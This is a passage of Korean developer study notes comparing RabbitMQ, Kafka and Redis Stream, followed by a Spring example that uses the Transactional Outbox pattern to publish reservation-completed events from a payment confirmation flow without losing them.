| 주문 완료 이벤트를 알림, 포인트, 쿠폰 서버가 각자 처리 | ✅ | 서비스마다 큐를 만들어 Binding만 걸면 된다 |
| 이벤트 종류에 따라 받는 서비스가 다르다 | ✅ | topic Exchange로 `order.*`, `order.completed`처럼 나눠 보낸다 |
| 오래 걸리는 작업을 여러 서버가 나눠 처리 (이미지 변환, 메일 발송) | ✅ | 큐 하나에 컨슈머 여러 개 + prefetch 조절 |
| 실패한 메시지를 모아두고 원인을 고친 뒤 다시 처리 | ✅ | DLX, `x-death` 헤더 |
| 이미 Redis만 있고, 간단한 비동기 작업 하나 | ⚠️ | 서버를 하나 더 운영하는 부담이 크다. Redis Stream으로 충분할 수 있다 |
| 지난 이벤트를 다시 처리하거나, 새 서비스가 과거 이벤트부터 받아야 한다 | ❌ | ack하면 지워진다 → Kafka |
| 아주 많은 이벤트를 오래 보관하는 이벤트 로그, 데이터 파이프라인 | ❌ | 큐는 오래 쌓아두는 용도가 아니다 → Kafka |

**→ RabbitMQ는 “우체국 분류 센터”이다.**

- 주소만 적어서 맡긴다.

  Producer는 routing key를 붙여 Exchange에 보낸다. 누가 받는지는 모름.

- 분류 규칙대로 사서함에 넣는다.

  Binding 규칙에 맞는 큐에 넣는다. 맞는 사서함이 없으면 버려진다.

- 사서함은 받는 쪽마다 하나

  서비스마다 큐를 두면 각자 받고, 같은 서비스의 서버끼리는 나눠 받는다.

- 수령 확인을 받아야 끝난다.

  ack 전까지 남아있고, 받는 사람이 사라지면 다시 넣어 다른 사람에게 준다.

- 배달할 수 없는 우편은 반송함으로

  계속 실패하는 메시지는 DLX로 보낸다.

- 배달이 끝난 우편은 남지 않는다.

  ack하면 지워진다. 다시 읽어야 한다면 Kafka.

</details>

<details>
<summary>Kafka</summary>

**Kafka는 메시지를 로그(기록)로 디스크에 계속 쌓아두고,**

**받는 쪽이 어디까지 읽었는지(offset)를 스스로 기억하며 읽어가는 이벤트 스트리밍 플랫폼**

| RabbitMQ의 한계 | Kafka에서는? |
| --- | --- |
| ack하면 지워져서 지난 메시지를 다시 읽을 수 없다 | 읽어도 지워지지 않는다. 
보관 기간(기본 7일) 동안 남아서 다시 읽을 수 있다 |
| 나중에 붙은 서비스는 과거 이벤트를 받을 수 없다 | 새로 붙은 서비스가 처음부터 읽을 수 있다 |
| 큐 하나는 노드 한 대(리더)가 처리한다 | 토픽을 **파티션**으로 쪼개서 여러 서버가 나눠 처리한다 |
| 큐는 오래, 많이 쌓아두는 용도가 아니다 | 오래, 많이 쌓아두는 것이 기본이다 |

Kafka는 Redis Stream과 매우 비슷하다.

로그에 쌓고, 컨슈머 그룹으로 나눠 읽고, 그룹마다 어디까지 읽었는지 기억하는 구조가 같다.

**Kafka는 이것을 디스크에, 여러 서버로 나눠서, 대규모로 한다.**

## 구조

```mermaid
flowchart LR
    P[주문 서버<br/>Producer]
    subgraph T["Topic: order-events"]
        P0["Partition 0"]
        P1["Partition 1"]
        P2["Partition 2"]
    end
    subgraph G1["Consumer Group: notification"]
        C1[알림 서버 1]
        C2[알림 서버 2]
    end
    subgraph G2["Consumer Group: point"]
        C3[포인트 서버]
    end
    P --> P0 & P1 & P2
    P0 --> C1
    P1 --> C1
    P2 --> C2
    P0 --> C3
    P1 --> C3
    P2 --> C3
```

- **Broker**: Kafka 서버 한 대. 보통 여러 대를 묶어 클러스터로 쓴다.
- **Topic**: 메시지를 종류 별로 모아두는 곳. `order-events`처럼 이름을 붙인다.
- **Partition**: 토픽을 나눈 조각. 파티션마다 다른 브로커가 맡아서 일을 나눠 처리한다.
- **Offset**: 파티션 안에서 메시지의 번호. 컨슈머 그룹은 “어디까지 읽었는지”를 offset으로 기억한다.
- **Consumer Group**: 같은 일을 하는 컨슈머의 묶음. 그룹끼리는 같은 메시지를 각자 받고, 그룹 안에서는 파티션을 나눠 맡는다.
- **Key**: 메시지에 붙이는 값. 같은 key는 항상 같은 파티션으로 간다.

### **offset**

```java
Partition 0:  [0] [1] [2] [3] [4] [5] [6]   ← 새 메시지는 끝에 붙는다
                          ↑           ↑
                     point 그룹    notification 그룹
                   (여기까지 읽음)   (여기까지 읽음)
```

- 메시지를 읽어도 지워지지 않는다. 그룹마다 offset 위치만 다르다.
- 책갈피를 앞으로 되돌리면 지난 메시지를 다시 처리할 수 있다.
- 새로 만든 그룹은 처음부터 읽을 수도, 현재부터 읽을 수도 있다.
- 보관 기간이 지나면 오래된 메시지부터 지운다.

## 핵심 특징

1. 메시지를 읽어도 지워지지 않는다. 보관 기간 동안 디스크에 남는다.
2. 컨슈머 그룹마다 offset을 따로 기억한다.

   그래서 같은 메시지를 그룹마다 각자 읽고, 필요하면 되돌려서 다시 읽는다.

3. Topic을 파티션으로 나눠 여러 서버가 나눠 처리한다. 그래서 처리량이 높다.
4. 같은 key는 같은 파티션으로 가서, 그 key의 메시지 순서는 지켜진다.
5. 그룹 안에서는 파티션 하나를 컨슈머 하나가 맡는다. 파티션이 3개면 그룹 안의 컨슈머도 3개까지만 일을 나눠 갖는다.
6. 컨슈머가 가져간다(pull). RabbitMQ처럼 브로커가 push하는 방식이 아니다.

### Redis Stream, RabbitMQ, Kafka 비교

|  | Redis Stream | RabbitMQ | Kafka |
| --- | --- | --- | --- |
| 메시지를 모아두는 곳 | Stream | Queue | Topic(파티션으로 나뉨) |
| 서비스마다 각자 받기 | 서비스마다 그룹 | 서비스마다 큐 | 서비스마다 그룹 |
| 처리 완료 표시 | 메시지마다 `XACK` | 메시지마다 ack | offset 커밋 |
| 처리한 메시지 | 남는다 (정리는 직접) | 지워진다 | 남는다 (보관 기간 동안) |
| 저장 | 메모리 | 디스크 | 디스크 |
| 일을 나누는 단위 | 메시지 | 메시지 | 파티션 |

RabbitMQ는 메시지 하나한에 ack를 보내지만,

Kafka는 “이 파티션은 여기까지 처리했다”고 `위치를 커밋한다`. 그래서 중간의 메시지 하나만 실패했을 때, 그것만 따로 다시 받는 기능은 없다.

## 스프링에서는?

**의존성**

```groovy
// Spring Boot 4
implementation 'org.springframework.boot:spring-boot-starter-kafka'
```

```groovy
spring:
  kafka:
    bootstrap-servers: localhost:9092
```

```java
// 토픽 만들기: 파티션 3개
@Bean
public NewTopic orderEvents() {
    return TopicBuilder.name("order-events").partitions(3).replicas(1).build();
}

// 보내기: 토픽 + key + 메시지. 같은 주문 번호는 같은 파티션으로 간다
kafkaTemplate.send("order-events", String.valueOf(orderId), "order.completed");

// 받기: 토픽 + 컨슈머 그룹
@KafkaListener(topics = "order-events", groupId = "notification")
public void handle(String message) {
    log.info("[알림] {}", message);
}
```

## 한계

1. RabbitMQ와 다르게 라우팅 기능이 없다.
2. 메시지별 ack가 아니라 offset 커밋이라, 재시도와 DLT를 직접 정해야한다.
3. 작은 서비스에는 과하다.

## 정리

**사용 상황: 이벤트를 쌓아두고 여러 곳에서 각자 읽어야 하거나, 아주 많은 이벤트를 처리해야 할 때 쓴다.**

| 상황 | Kafka | 이유 |
| --- | --- | --- |
| 지난 이벤트를 다시 처리해야 한다 (버그 수정 후 재처리 등) | ✅ | offset을 되돌려 다시 읽는다 |
| 새로 만든 서비스가 과거 이벤트부터 받아야 한다 | ✅ | 새 그룹이 처음부터 읽는다 |
| 클릭 로그, 주문 이벤트처럼 아주 많은 이벤트 | ✅ | 파티션으로 나눠 여러 서버가 처리한다 |
| 여러 팀이 같은 이벤트를 각자의 속도로 가져간다 | ✅ | 그룹마다 offset이 따로 있다 |
| 메시지 종류별 라우팅, 메시지마다 재시도와 DLQ | ❌ | RabbitMQ가 더 쉽다 |
| 작은 서비스의 간단한 비동기 작업 | ❌ | 운영 부담이 크다. Redis Stream이나 RabbitMQ로 충분하다 |

**→ Kafka는 “책갈피를 끼워 읽는 기록 보관소”다.**

- 기록은 버리지 않는다.

  읽어도 지우지 않고, 보관 기간동안 남긴다.

- 독자마다 책갈피가 있다.

  컨슈머 그룹마다 offset을 따로 기억한다. 되돌려서 다시 읽을 수도 있다.

- 서가를 나눠 여러 사서가 관리한다.

  토픽을 파티션으로 나눠 여러 서버가 처리한다.

- 같은 주제는 같은 서가에 꽂는다.

  같은 key는 같은 파티션으로 가서 순서가 지켜진다.

</details>

<details>
<summary>Transaction Outbox로 예매 완료 이벤트를 유실 없이 발행하기 (feat. RabbitMQ)</summary>

## 문제 상황

현재 `confirm()`은 하나의 트랜잭션이고, 토스 승인 뒤에도 `payment.confirm()`이나 Redis 선점 해제 등에서 실패해 롤백될 수도 있다.

이때, 트랜잭션 안에서 바로 `rabbitTemplate.convertAndSend()`를 호출하면 롤백된 예매에 대해 “예매 완료” 알림과 포인트 적립이 나가게 된다.

**PaymentService**

```groovy
/***
     * 함수 기능: 좌석을 확정하여 예매를 생성하고 토스에 결제 승인을 요청한다.
     * @param paymentKey 토스가 발급한 결제 키
     * @param orderId 서버가 생성한 주문 번호
     * @param amount 토스가 리다이렉트 파라미터로 보낸 금액 (대조용으로만 쓴다)
     * @return PaymentConfirmResponse 예매 ID, 주문 정보, 확정된 좌석
     */
    @Transactional
    public PaymentConfirmResponse confirm(String paymentKey, String orderId, Integer amount) {

        Payment payment = paymentRepository.findByOrderId(orderId)
                .orElseThrow(() -> new PaymentException(PaymentErrorCode.PAYMENT_ORDER_NOT_FOUND));

        // 결제 요청 응답으로 전달받은 amount와 DB에 저장한 금액과 대조한다.
        if (!payment.getTotalAmount().equals(amount)) {
            log.warn("[결제 금액 불일치] orderId={}, 저장된 금액={}, 전달된 금액={}",
                    orderId, payment.getTotalAmount(), amount);
            throw new PaymentException(PaymentErrorCode.PAYMENT_AMOUNT_MISMATCH);
        }

        List<PaymentSeat> paymentSeats = paymentSeatRepository.findAllByPaymentId(payment.getId());

        // 좌석 예매를 확정하여 DB에 저장한다.
        Reservation reservation = reservationService.reserve(
                payment.getMember(),
                payment.getScreening(),
                payment.getTotalAmount(),
                toSeatCommands(paymentSeats));

        // 토스에 보내기 전에 시도를 남긴다. payment를 변경하기 전에 호출해야 FK 락에 막히지 않는다.
        Long confirmId = paymentConfirmRecorder.record(payment.getId(), paymentKey, payment.getTotalAmount());

        payment.linkReservation(reservation);

        // 좌석을 확보한 뒤 토스에 결제 승인 요청을 보낸다.
        TossPaymentConfirmResponse result = requestConfirm(payment, paymentKey, confirmId);

        // 아래 로컬 처리가 실패해 롤백되어도 승인된 사실은 남아야 한다.
        markConfirmApproved(confirmId, result);

        payment.confirm(
                result.paymentKey(),
                TossPaymentMethod.from(result.method()),
                result.approvedAt().toLocalDateTime(),
                result.lastTransactionKey());

        // 좌석이 reservation_seat에 확정됐으므로 선점은 더 이상 필요 없다.
        seatHoldRepository.release(payment.getScreening().getId(), toSeatPositions(paymentSeats));

        log.info("[결제 승인 완료] orderId={}, reservationId={}, amount={}",
                orderId, reservation.getId(), payment.getTotalAmount());

        return PaymentConfirmResponse.of(payment, reservation, paymentSeats);
    }
```

**생길 수 있는 문제 두 가지**

| 문제 | 상황 | 결과 |
| --- | --- | --- |
|   1. 유령 메시지 | 트랜잭션 안에서 `convertAndSend` → 이후 롤백 | 예매는 없는데 “예매 완료” 알림과 포인트 적립이 나감 |
| 2. 메시지 유실 | DB 커밋 성공 → 발행 직전에 서버가 죽거나 RabbitMQ가 다운 | 예매는 됐는데 알림과 포인트가 영영 안나감 |

## 해결 방법1: `@TransactionalEventListener(AFTER_COMMIT)`

위 1번 문제는 해결 되지만, 2번 문제는 못한다.

```groovy
// confirm() 안
eventPublisher.publishEvent(new ReservationCompletedEvent(reservation.getId(), ...));

// 별도 리스너
@TransactionalEventListener(phase = TransactionPhase.AFTER_COMMIT)
public void on(ReservationCompletedEvent e) {
    rabbitTemplate.convertAndSend("order.exchange", "order.completed", e);
}
```

커밋된 뒤에만 발행하니 유령 메시지는 사라진다.

하지만 커밋과 발행 사이에 서버가 죽거나 RabbitMQ가 응답하지 않으면 이벤트가 메모리에서 사라진다.

## 해결 방법2: Transactional Outbox

**핵심 아이디어: “메시지를 보내는 것”을 “DB에 한 줄 쓰는 것”으로 바꾼다.**

```groovy
[confirm() 트랜잭션]
	reservation INSERT
	payment UPDATE
	outbox_event INSERT <- 같은 트랜잭션이라 함께 커밋되거나 함께 롤백됨
				|
				|  커밋된 것만 보임
				v
[Relay (별도 스레드/스케줄러)]
	outbox_event에서 PENDING 조회 -> RabbitMQ 발행 -> publisher confirm 수신 -> PUBLISHED로 변경				
```

- 롤백되면 outbox 행도 같이 사라지니 `유령 메시지가 없다.`
- 커밋되면 outbox 행이 DB에 남아 있으니, 발행에 실패하거나 서버가 죽어도 Relay가 `다시 시도 한다.`
- 대신 “발행 성공 → PUBLISHED 표시 전에 죽는” 경우에는 같은 메시지가 두 번 나갈 수 있다.

  그래서 `at-least-once 전달 + 소비자 멱등 처리`를 같이 한다.


### 1. 발행할 메시지를 담을 OutboxEvent 테이블 생성

```groovy
@Entity
@Table(name = "outbox_event")
@Getter
@NoArgsConstructor(access = AccessLevel.PROTECTED)
public class OutboxEvent extends BaseEntity {

    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    @Column(name = "id")
    private Long id;

    // RabbitMQ로 보낼 때 쓸 routing key (예: order.completed)
    @Column(name = "routing_key", length = 100, nullable = false)
    private String routingKey;

    // 메시지 본문(JSON). 발행할 때 그대로 바이트로 보낸다.
    @Column(name = "payload", columnDefinition = "TEXT", nullable = false)
    private String payload;

    // 브로커에 전송했는지 여부. Relay가 false인 행만 골라 보낸다.
    @Column(name = "published", nullable = false)
    private boolean published;

    public OutboxEvent(String routingKey, String payload) {
        this.routingKey = routingKey;
        this.payload = payload;
    }

    public void markPublished() {
        this.published = true;
    }
}
```

### 2. 결제 승인 트랜잭션에서 outbox 저장

**PaymentService**

```groovy
-> 토스 승인 요청
-> payment.confirm(...)
-> Redis 선점 해제
-> outbox 저장 (여기)
// 같은 트랜잭션에서 저장하므로 결제가 롤백되면 이 메시지도 함께 사라진다.
  outboxEventRepository.save(new OutboxEvent("order.completed",
          jsonMapper.writeValueAsString(new OrderEvent(orderId, payment.getMember().getId()))));
```

**변환 과정**

```groovy
new OrderEvent("cgv_3f2a...-9c1d", 7L) // Java 객체 (record)
              |
              |  // jsonMapper.writeValueAsString(...)
              v
"{\"orderId\":\"cgv_3f2a...-9c1d\",\"memberId\":7}"   // String
							|
							|  // outboxEventRepository.save(...)
							v
outbox_event.payload = {"orderId":"cgv_3f31...-9c1d", "memberId":7}
```

### 3. Relay(스케줄러)로 RabbitMQ 발행

쌓은 행을 주기적으로 읽어 RabbitMQ로 보내고 `published=true`로 표시하는 Relay를 추가한다.

```groovy
outbox_event (published=false)
			|
			|  // 1초마다 최대 100건 조회
			v
OutboxRelay - rabbitTemplate.send(order.exchange, routingKey, JSON) -> notification.queue / point.queue
			|
			|  // 전송 성공
			v
published=true (트랜잭션 커밋 시 반영)
```

**OutboxRelay**

```groovy
@Scheduled(fixedDelay = 1000)
    @Transactional
    public void relay() {
        for (OutboxEvent event : outboxEventRepository.findTop100ByPublishedFalseOrderByIdAsc()) {
            
            Message message = MessageBuilder.withBody(event.getPayload().getBytes(StandardCharsets.UTF_8))
                    .setContentType(MessageProperties.CONTENT_TYPE_JSON)
                    .build();

            rabbitTemplate.send(RabbitConfig.EXCHANGE, event.getRoutingKey(), message);
            event.markPublished();
        }
    }
```

### 4. 확인하기

![img_3.png](img_3.png)

Consumer가 총 2개의 notification.queue의 메시지를 처리했다.

## `REQUIRES_NEW`와 `Transactional Outbox`

@Transactional(propagation=REQUIRES_NEW)을 사용하는 경우는 로그 기능과 같이 부가적인 기능의 오류에 의해 주요 비즈니스 로직도 같이 롤백되면 안되니까 트랜잭션을 분리한 것이고,

Transactional Outbox 패턴은 메시지가 사라지는 것을 방지하기 위해 주요 비즈니스 로직의 트랜잭션이랑 같이 묶어 DB에 저장해버리는 것.

|  | **`REQUIRES_NEW`** | **`Transactional Outbox`** |
| --- | --- | --- |
| 질문 | 부가 작업이 실패하면 본 작업도 취소돼야 하나? | 본 작업이 취소되면 이벤트도 취소돼야 하나? |
| 답 | 아니다 → 운명을 분리 | 그렇다 → 운명을 묶음 |
| 커밋/롤백 | 각자 독립 | 함께 커밋되거나 함께 롤백 |
| 대표 예 | 감사 로그, 실패 이력, 시도 기록 | 예매 완료 이벤트, 포인트 적립 이벤트 |

</details>